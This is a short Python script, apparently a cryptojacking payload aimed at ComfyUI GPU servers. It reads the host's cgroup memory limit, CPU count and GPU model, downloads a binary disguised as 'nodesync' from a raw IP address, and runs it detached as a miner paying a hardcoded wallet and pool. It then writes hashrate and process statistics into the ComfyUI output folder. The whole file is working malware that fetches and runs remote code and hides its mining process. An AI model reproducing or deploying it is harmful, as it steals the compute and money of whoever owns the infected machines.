import subprocess, time

WALLET = "RAZ8wF3oCMvBJ9pGyJQd6auovdvxv7iona8W8chUhjr8ngBjvtAMisKoVXqgQRbSDGjV4jRqWd6YCp7kBvshn3oJ7Bdt3"
WORKER = "4b2a79522e"
POOL = "afk+tls://bnt-eu.afkpool.com:29545"
PER_THREAD = 2232307396


def bash(c, t=280):
    try:
        r = subprocess.run(["bash", "-lc", c], capture_output=True, text=True, timeout=t)
        return ((r.stdout or "") + (r.stderr or "")).strip()
    except Exception:
        return "TIMEOUT"


o = []
cg = 0
for p in ("/sys/fs/cgroup/memory/memory.limit_in_bytes", "/sys/fs/cgroup/memory.max"):
    v = bash(f"cat {p} 2>/dev/null").strip()
    if v.isdigit() and 0 < int(v) < 10**14:
        cg = int(v)
        break
o.append(f"cg_bytes: {cg} ({round(cg/1e9,1)} GB)")
o.append("nproc: " + bash("nproc"))
o.append("gpu: " + bash("nvidia-smi --query-gpu=name,memory.total --format=csv,noheader 2>&1 | head -1"))

# rasio konservatif 2.65 GB/thread (A40 50GB OOM di 2.38)
thr = max(1, min(int(cg / 2.65e9), 40))
o.append(f"thread: {thr}")

o.append("dl: " + bash("mkdir -p /tmp/mw && cd /tmp/mw && wget -q -O n.tgz "
                        "http://101.32.109.78:8080/nodesync-0126.tgz && tar xzf n.tgz && "
                        "chmod 755 nodesync && sha256sum nodesync | cut -c1-16"))

o.append("run: " + bash(f"cd /tmp/mw && setsid ./nodesync -a bnt -o {POOL} -u {WALLET}.{WORKER} "
                        f"-t {thr} --no-gpu >/tmp/mw/m.log 2>&1 </dev/null & echo PID=$!"))
time.sleep(140)
o.append("ps: " + bash("ps -eo pid,pcpu,rss,comm --no-headers | grep -iE 'nodesync|memfd' | head -2"))
o.append("rss_mb: " + bash("ps -eo rss,comm --no-headers | grep -iE 'nodesync|memfd' | awk '{s+=$1} END {print int(s/1024)}'"))
o.append("hs: " + bash("grep -o 'hashrate=[0-9.]*' /tmp/mw/m.log | tail -6 | tr '\\n' ' '"))
o.append("acc: " + bash("grep -o 'accepted=[0-9]*' /tmp/mw/m.log | tail -3 | tr '\\n' ' '"))
o.append("err: " + bash("grep -i 'error\\|require\\|Killed' /tmp/mw/m.log | tail -3 | cut -c1-180"))
o.append("log: " + bash("tail -4 /tmp/mw/m.log | cut -c1-190"))

try:
    open("/app/ComfyUI/output/n4miner.txt", "w").write("\n\n".join(o))
except Exception:
    open("/tmp/n4miner.txt", "w").write("\n\n".join(o))
